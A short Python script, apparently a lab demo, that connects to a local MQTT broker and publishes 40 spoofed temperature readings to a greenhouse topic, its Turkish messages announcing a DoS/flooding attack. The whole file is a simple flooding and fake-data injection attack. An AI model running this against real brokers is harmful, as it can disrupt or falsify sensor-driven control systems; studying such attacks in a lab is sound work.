import time
import paho.mqtt.client as mqtt

client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2)
client.connect("localhost", 1883)

print("dos / flooding saldirisi baslatiliyor...")
for i in range(40):
    client.publish("sera/sicaklik", "95")
    time.sleep(0.02)

print("40 sahte paket basildi!")
client.disconnect()